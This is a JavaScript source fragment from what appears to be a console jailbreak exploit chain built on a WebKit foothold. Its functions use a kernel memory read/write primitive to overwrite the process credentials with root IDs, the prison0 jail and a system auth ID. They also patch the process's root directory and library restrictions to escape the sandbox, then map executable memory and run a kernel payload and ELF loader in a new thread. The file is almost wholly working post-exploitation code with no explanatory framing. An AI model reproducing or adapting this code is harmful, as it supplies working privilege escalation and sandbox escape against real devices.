//#region Constants
const SYSCORE_AUTHID = new BInt('0x4800000000000007');

fn.pthread_create = new NativeFunction(webkit_base.add(impl.wk_pthread_create), 'number');
fn.pthread_join = new NativeFunction(webkit_base.add(impl.wk_pthread_join), 'number');
//#endregion
//#region Functions
async function patch_proc(p, kp) {
  const p_fd = await kview(p).getBInt(0x48, true);
  const kp_fd = await kview(kp).getBInt(0x48, true);
  const root_vnode = await kview(kp_fd).getBInt(0x08, true);

  await kview(p_fd).setBInt(0x08, root_vnode, true);
  await kview(p_fd).setBInt(0x10, root_vnode, true);
  await kview(p_fd).setBInt(0x18, 0, true);

  const p_dynlib = await kview(p).getBInt(0x3e8, true);

  await kview(p_dynlib).setBInt(0xf0, 0, true);
  await kview(p_dynlib).setBInt(0xf8, -1, true);
  await kview(p_dynlib).setInt32(impl.k_dynlib_status, 0, true);

  const dynlib_eboot = await kview(p_dynlib).getBInt(0, true);
  const eboot_segments = await kview(dynlib_eboot).getBInt(0x40, true);

  await kview(eboot_segments).setBInt(0x08, 0, true);
  await kview(eboot_segments).setBInt(0x10, -1, true);
}

async function jailbreak() {
  const p = await pfind(await fn.getpid.invoke());
  const kp = await pfind(0);
  const p_ucred = await kview(p).getBInt(0x40, true);
  const kp_ucred = await kview(kp).getBInt(0x40, true);
  const prison0 = await kview(kp_ucred).getBInt(0x30, true);

  await kview(p_ucred).setInt32(0x04, 0, true);
  await kview(p_ucred).setInt32(0x08, 0, true);
  await kview(p_ucred).setInt32(0x0c, 0, true);
  await kview(p_ucred).setInt32(0x10, 1, true);
  await kview(p_ucred).setInt32(0x14, 0, true);
  await kview(p_ucred).setInt32(0x18, 0, true);
  await kview(p_ucred).setBInt(0x30, prison0, true);
  await kview(p_ucred).setBInt(0x58, SYSCORE_AUTHID, true);
  await kview(p_ucred).setBInt(0x60, -1, true);
  await kview(p_ucred).setBInt(0x68, -1, true);
  await kview(p_ucred).setUint8(0x83, 0x80);

  await patch_proc(p, kp);
}

async function post_jailbreak() {
  const kexp_u8 = await load_file('payloads/kexp.bin');
  const elfldr_u8 = await load_file('payloads/elfldr.elf');
  const kexp_addr = kexp_u8.buffer.data();
  const kexp_page_size = kexp_u8.length.alignUp(PAGE_SIZE);
  const elfldr_addr = elfldr_u8.buffer.data();
  const elfldr_size = elfldr_u8.length;
  const exec_fd = await fn.jitshm_create.invoke(0, kexp_page_size, 7);
  const map_addr = await fn.mmap.invoke(0, kexp_page_size, 7, 0, exec_fd, 0);

  if (map_addr.eq(-1)) {
    throw new SyscallError(`Unable to map memory with size ${kexp_page_size.hex()}`);
  }

  mem.copy(map_addr, kexp_addr, kexp_u8.length);

  const pthread_addr_addr = mem.alloc(8);
  const payload_args = mem.alloc(0x28);
  const args_view = arw.view(payload_args);
  const pipe_fds = [master_pipe[0], master_pipe[1], victim_pipe[0], victim_pipe[1]];

  for (let i = 0; i < pipe_fds.length; i++) {
    args_view.setInt32(i * 4, pipe_fds[i], true);
  }

  args_view.setBInt(0x10, allproc, true);
  args_view.setBInt(0x18, elfldr_addr, true);
  args_view.setBInt(0x20, elfldr_size, true);

  if (await fn.pthread_create.invoke(pthread_addr_addr, 0, map_addr, payload_args)) {
    throw new Error('Unable to create bin thread');
  }

  const pthread_addr = arw.view(pthread_addr_addr).getBInt(0, true);
  const pthread_id = arw.view(pthread_addr).getBInt(0, true);
  const ret_addr = mem.alloc(8);

  if (await fn.pthread_join.invoke(pthread_addr, ret_addr)) {
    throw new Error(`Unable to join thread ${pthread_id}`);
  }

  if (await fn.munmap.invoke(map_addr, kexp_page_size)) {
    throw new SyscallError(`Unable to munmap ${map_addr}`);
  }

  if ((await fn.close.invoke(exec_fd)) === -1) {
    throw new SyscallError(`Unable to close fd ${exec_fd}`);
  }

  mem.free(pthread_addr_addr);
  mem.free(payload_args);
  mem.free(ret_addr);
}
//#endregion
